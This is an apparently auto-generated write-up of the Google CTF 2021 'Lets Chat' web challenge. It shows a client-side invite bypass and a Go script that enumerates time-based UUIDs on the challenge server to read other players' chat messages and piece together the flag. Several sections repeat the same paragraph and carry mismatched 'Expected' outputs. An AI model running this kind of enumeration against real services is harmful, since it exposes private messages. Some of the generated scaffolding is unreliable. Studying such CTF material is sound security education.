# Lets Chat

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-8DA7FCBEF662CF86`
> Repository: google/google-ctf
> Original path: 2021/quals/web-letschatserver/README.md
> Source: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2021/quals/web-letschatserver/README.md
> License: Apache-2.0
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `encoding`
**Platform:** 2021
**Difficulty:** 

## Description

On visiting the page players are presented with a form to submit an invite code. Using the form returns the message "Don't even bother". If you investigate the JavaScript, you would see this code: To bypass the invite code, you could run $("#invite").hide() in the JavaScript console. After hiding the invite overlay you can register an account and login.

## Concept

On visiting the page players are presented with a form to submit an invite code. Using the form returns the message "Don't even bother". If you investigate the JavaScript, you would see this code: To bypass the invite code, you could run $("#invite").hide() in the JavaScript console. After hiding the invite overlay you can register an account and login.

## Objective

Reproduce the documented solution for Lets Chat and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Bypassing the invite code
- Understanding the application
- Understanding the application (command 2)
- Understanding the application (command 3)

## Tools

strings

## Phases

### exploitation: Bypassing the invite code

On visiting the page players are presented with a form to submit an invite code. Using the form returns the message "Don't even bother". If you investigate the JavaScript, you would see this code: To bypass the invite code, you could run $("#invite").hide() in the JavaScript console. After hiding the invite overlay you can register an account and login.

```javascript
function inviteCode() {
  let c = $("#inviteCode").val();
  $.post( "/invitecode", {"code": c})
  .done(function(data) {
    $("#invite").hide()
  })
  .fail(function(data) {
    alert("You tried to guess it! tsk tsk tsk")
  })
}
```

**Expected:** returns the message "Don't even bother".

### analysis: Understanding the application

Once logged in, you can create, join and leave chat rooms and obviously send messages. All messages appear in the chat rooms as *. When you send a message, it takes a few seconds for it to show up in the chat room. If you look at the traffic you will see: 1. POST message to /message which responds with "OK" 2. A POST to /poll which returns a collection of UUIDs. 3. A GET to a different domain with the path set to the UUID which returns the content of the message (Player:*). It's noteworthy that

Documented artifact:
Version: 1 (Date & Mac)
Variant: 1 (Standard)
Generated: 2021-07-20 17:22:47 (UTC)
Sequence: 49151
MAC Address: 5E:91:C0:EF:B8:0A

**Expected:** 19fca4c3-e97f-11eb-b0ba-5e91c0efb80a
4c0df4e7-e97f-11eb-b0ba-5e91c0efb80a

### analysis: Understanding the application (command 2)

Once logged in, you can create, join and leave chat rooms and obviously send messages. All messages appear in the chat rooms as *. When you send a message, it takes a few seconds for it to show up in the chat room. If you look at the traffic you will see: 1. POST message to /message which responds with "OK" 2. A POST to /poll which returns a collection of UUIDs. 3. A GET to a different domain with the path set to the UUID which returns the content of the message (Player:*). It's noteworthy that

Documented artifact:
33085482-e985-11eb-b0ba-5e91c0efb80a
33085484-e985-11eb-b0ba-5e91c0efb80a
33085489-e985-11eb-b0ba-5e91c0efb80a
3308548d-e985-11eb-b0ba-5e91c0efb80a
3308548f-e985-11eb-b0ba-5e91c0efb80a
313e98e5-e985-11eb-b0ba-5e91c0efb80a
313e98e8-e985-11eb-b0ba-5e91c0efb80a
313e98ed-e985-11eb-b0ba-5e91c0efb80a
313e98ef-e985-11eb-b0ba-5e91c0efb80a
313e98f1-e985-11eb-b0ba-5e91c0efb80a
2f74bc34-e985-11eb-b0ba-5e91c0efb80a
2f74bc36-e985-11eb-b0ba-5e91c0efb80a
2f74bc39-e985-11eb-b0ba-5e91c0efb80a
2f74bc3d-e985-11eb-b0ba-5e91c0efb80a
2f74bc3f-e985-11eb-b0ba-5e91c0efb80a
2daafb13-e985-11eb-b0ba-5e91c0efb80a
2daafb15-e985-11eb-b0ba-5e91c0efb80a
2daafb19-e985-11eb-b0ba-5e91c0efb80a
2daafb1e-e985-11eb-b0ba-5e91c0efb80a
2daafb20-e985-11eb-b0ba-5e91c0efb80a
2be13ec4-e985-11eb-b0ba-5e91c0efb80a
2be13eca-e985-11eb-b0ba-5e91c0efb80a
2be13ecc-e985-11eb-b0ba-5e91c0efb80a
2be13ed0-e985-11eb-b0ba-5e91c0efb80a
2be13ed2-e985-11eb-b0ba-5e91c0efb80a

**Expected:** 19fca4c3-e97f-11eb-b0ba-5e91c0efb80a
4c0df4e7-e97f-11eb-b0ba-5e91c0efb80a

### analysis: Understanding the application (command 3)

Once logged in, you can create, join and leave chat rooms and obviously send messages. All messages appear in the chat rooms as *. When you send a message, it takes a few seconds for it to show up in the chat room. If you look at the traffic you will see: 1. POST message to /message which responds with "OK" 2. A POST to /poll which returns a collection of UUIDs. 3. A GET to a different domain with the path set to the UUID which returns the content of the message (Player:*). It's noteworthy that

```golang
package main

import (
	"fmt"
	"github.com/google/uuid"
)

func main() {
	ids := []string{
    ...
	}
	var lastsec, lastnsec int64
	for i, id := range ids {
		uid, _ := uuid.Parse(id)
		sec, nsec := uid.Time().UnixTime()
		if i > 1 {
			fmt.Printf("secdiff: %d hundred nsecdiff: %d\n", lastsec-sec, (lastnsec-nsec)/100)
		}
		lastsec = sec
		lastnsec = nsec
	}
}
```

**Expected:** 19fca4c3-e97f-11eb-b0ba-5e91c0efb80a
4c0df4e7-e97f-11eb-b0ba-5e91c0efb80a

### exploitation: Solution

Now we know that we can trivially read other players messages, let's see if there are any interesting messages sent in the same batch as our messages. The code below searches +-100 UUIDs from our base UUID: Filtering out "No Results" and and "Player:*" we see that there is one unusual message per "batch" of messages: Keep searching and you will eventually get the hunter2 meme conversation and all the parts of the flag:

```golang
package main

import (
	"fmt"
	"strings"
	"sync"

	"io/ioutil"
	"net/http"

	"encoding/binary"
	"encoding/hex"

	"github.com/google/uuid"
)

func main() {
	ids := []string{
		"3308548f-e985-11eb-b0ba-5e91c0efb80a",
		"313e98f1-e985-11eb-b0ba-5e91c0efb80a",
		"2f74bc3f-e985-11eb-b0ba-5e91c0efb80a",
		"2daafb20-e985-11eb-b0ba-5e91c0efb80a",
		"2be13ed2-e985-11eb-b0ba-5e91c0efb80a",
	}
	for _, id := range ids {
		uid, _ := uuid.Parse(id)
		wg := &sync.WaitGroup{}
		for j := 1; j < 100; j++ {
			wg.Add(2)
			go guess(encodeHex(uid, j), wg)
			go guess(encodeHex(uid, -j), wg)
		}
		wg.Wait()
	}
}

func guess(id string, wg *sync.WaitGroup) {
	defer wg.Done()
	req, _ := http.NewRequest("GET", fmt.Sprintf("http://letschat-messages-web.2021.ctfcompetition.com/%s", id), nil)
	client := &http.Client{}
	resp, err := client.Do(req)
	if err != nil {
		fmt.Println(err)
		return
	}
	defer resp.Body.Close()
	body, _ := ioutil.ReadAll(resp.Body)
	if strings.Contains(string(body), "No results") || strings.Contains(string(body), "Player:*******") {
		return
	}
	fmt.Printf("%s:%s\n", id, string(body))
}

func encodeHex(uid uuid.UUID, inc int) string {
	uuid, _ := uid.MarshalBinary()
	dst := [36]byte{}
	var newNanoSec uint32
	if inc < 0 {
		newNanoSec = binary.BigEndian.Uint32(uuid[0:4]) - uint32(inc*-1)
	} else {
		newNanoSec = binary.BigEndian.Uint32(uuid[0:4]) + uint32(inc)
	}
	newNanoSecSlice := [4]byte{}
	binary.BigEndian.PutUint32(newNanoSecSlice[:], newNanoSec)
	hex.Encode(dst[:], newNanoSecSlice[:])
	dst[8] = '-'
	hex.Encode(dst[9:13], uuid[4:6])
	dst[13] = '-'
	hex.Encode(dst[14:18], uuid[6:8])
	dst[18] = '-'
	hex.Encode(dst[19:23], uuid[8:10])
	dst[23] = '-'
	hex.Encode(dst[24:], uuid[10:])
	return string(dst[:])
}
```

### exploitation: Solution (command 2)

Now we know that we can trivially read other players messages, let's see if there are any interesting messages sent in the same batch as our messages. The code below searches +-100 UUIDs from our base UUID: Filtering out "No Results" and and "Player:*" we see that there is one unusual message per "batch" of messages: Keep searching and you will eventually get the hunter2 meme conversation and all the parts of the flag:

Documented artifact:
2be13ebd-e985-11eb-b0ba-5e91c0efb80a:AzureDiamond:oh, ok.
2daafb0c-e985-11eb-b0ba-5e91c0efb80a:Cthon98:hey, if you type in your pw, it will show as stars
2f74bc2e-e985-11eb-b0ba-5e91c0efb80a:Cthon98:********* see!
313e98dc-e985-11eb-b0ba-5e91c0efb80a:AzureDiamond:FLAG_PART_1[<REDACTED_FLAG>
3308547c-e985-11eb-b0ba-5e91c0efb80a:AzureDiamond:doesnt look like stars to me

### exploitation: Solution (command 3)

Now we know that we can trivially read other players messages, let's see if there are any interesting messages sent in the same batch as our messages. The code below searches +-100 UUIDs from our base UUID: Filtering out "No Results" and and "Player:*" we see that there is one unusual message per "batch" of messages: Keep searching and you will eventually get the hunter2 meme conversation and all the parts of the flag:

Documented artifact:
Cthon98:hey, if you type in your pw, it will show as stars
Cthon98:********* see!
AzureDiamond:FLAG_PART_1[<REDACTED_FLAG>
AzureDiamond:doesnt look like stars to me
Cthon98:AzureDiamond *******
Cthon98:thats what I see
AzureDiamond:oh, really?
Cthon98:Absolutely
AzureDiamond:you can go FLAG_PART_2[your] my FLAG_PART_3[way]-ing FLAG_PART_4[to]
AzureDiamond:haha, does that look funny to you?
Cthon98:lol, yes. See, when YOU type FLAG_PART_5[the], it shows to us as *******
AzureDiamond:thats neat, I didnt know Lack did that
Cthon98:yep, no matter how many times you type FLAG_PART_6[winning], it will show to us as *******
AzureDiamond:awesome!
AzureDiamond:wait, how do you know my pw?
Cthon98:er, I just copy pasted YOUR ******'s and it appears to YOU as FLAG_PART_7_FINAL_PART[flag}] cause its your pw
AzureDiamond:oh, ok.

## Source

- Repository: `google/google-ctf`
- Path: `2021/quals/web-letschatserver/README.md`
- Commit: `3aae686bc6fc976304c7d50b9c3b6b6ada3613a7`
- URL: https://github.com/google/google-ctf/blob/3aae686bc6fc976304c7d50b9c3b6b6ada3613a7/2021/quals/web-letschatserver/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
